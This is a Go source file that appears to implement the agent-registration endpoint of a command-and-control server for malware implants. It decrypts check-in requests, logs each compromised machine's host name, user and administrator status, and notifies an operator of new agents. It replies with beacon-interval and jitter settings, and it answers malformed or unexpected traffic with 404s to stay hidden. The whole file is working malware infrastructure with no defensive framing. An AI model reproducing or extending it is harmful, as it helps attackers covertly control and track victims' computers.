package handles

import (
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"

	"github.com/google/uuid"

	"server/crypto"
	"server/db"
	"server/notify"
)

func extractInfo(data map[string]interface{}) map[string]interface{} {
	info := make(map[string]interface{})

	if v, ok := data["ComputerName"]; ok && v != nil {
		info["host"] = v
	}
	if v, ok := data["UserName"]; ok && v != nil {
		info["user"] = v
	}
	if v, ok := data["IsAdministrator"]; ok && v != nil {
		switch t := v.(type) {
		case bool:
			if t {
				info["admin"] = 1
			} else {
				info["admin"] = 0
			}
		case float64:
			if t != 0 {
				info["admin"] = 1
			} else {
				info["admin"] = 0
			}
		default:
			info["admin"] = 0
		}
	}
	if v, ok := data["version"]; ok && v != nil {
		info["version"] = v
	}

	if nested, ok := data["info"].(map[string]interface{}); ok {
		if v, ok := nested["host"]; ok {
			info["host"] = v
		}
		if v, ok := nested["user"]; ok {
			info["user"] = v
		}
		if v, ok := nested["admin"]; ok {
			info["admin"] = v
		}
		if v, ok := nested["version"]; ok {
			info["version"] = v
		}
	}

	return info
}

func HandleRegister(w http.ResponseWriter, r *http.Request) {
	ip := r.RemoteAddr
	if forwarded := r.Header.Get("X-Forwarded-For"); forwarded != "" {
		ip = forwarded
	}

	if r.Method != http.MethodPost {
		http.NotFound(w, r)
		return
	}

	body, err := io.ReadAll(r.Body)
	if err != nil {
		log.Printf("[REG] <- %s: 404 (read body error: %v)", ip, err)
		http.NotFound(w, r)
		return
	}
	raw, err := crypto.DecryptBody(string(body))
	if err != nil {
		log.Printf("[REG] decrypt failed from=%s err=%v -> returning 404", ip, err)
		http.NotFound(w, r)
		return
	}

	var data map[string]interface{}
	if uErr := json.Unmarshal(raw, &data); uErr != nil {
		log.Printf("[REG] json unmarshal failed from=%s err=%v raw_len=%d -> returning 404", ip, uErr, len(raw))
		http.NotFound(w, r)
		return
	}

	if action, _ := data["action"].(string); action != "register" {
		log.Printf("[!] register: bad action from %s: %v -> returning 404", ip, data["action"])
		http.NotFound(w, r)
		return
	}

	agentID, _ := data["id"].(string)
	isNew := false
	if agentID == "" {
		agentID = uuid.NewString()
		db.AgentCreate(agentID, map[string]interface{}{}, ip)
		isNew = true
	} else if !db.AgentExists(agentID) {
		db.AgentCreate(agentID, map[string]interface{}{}, ip)
		isNew = true
	}

	infoData := extractInfo(data)
	if len(infoData) > 0 {
		db.AgentUpdateInfo(agentID, infoData, ip)
	}

	if isNew {
		notify.NewAgent(agentID, ip, infoData)
	}
	log.Printf("[REG] agent %s from %s (new=%v)", agentID, ip, isNew)

	resp := map[string]interface{}{
		"status": "ok",
		"id":     agentID,
		"config": map[string]interface{}{
			"beacon_interval_ms": 60000,
			"jitter_percent":     20,
		},
	}

	jsonBytes, mErr := json.Marshal(resp)
	if mErr != nil {
		log.Printf("[REG] <- %s (id=%s): 500 (json marshal error: %v)", ip, agentID, mErr)
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}

	encoded, encErr := crypto.EncryptBody(jsonBytes)
	if encErr != nil {
		log.Printf("[REG] <- %s (id=%s): 500 (encrypt error: %v)", ip, agentID, encErr)
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}

	w.Header().Set("Content-Type", "text/html")
	fmt.Fprint(w, encoded)
}
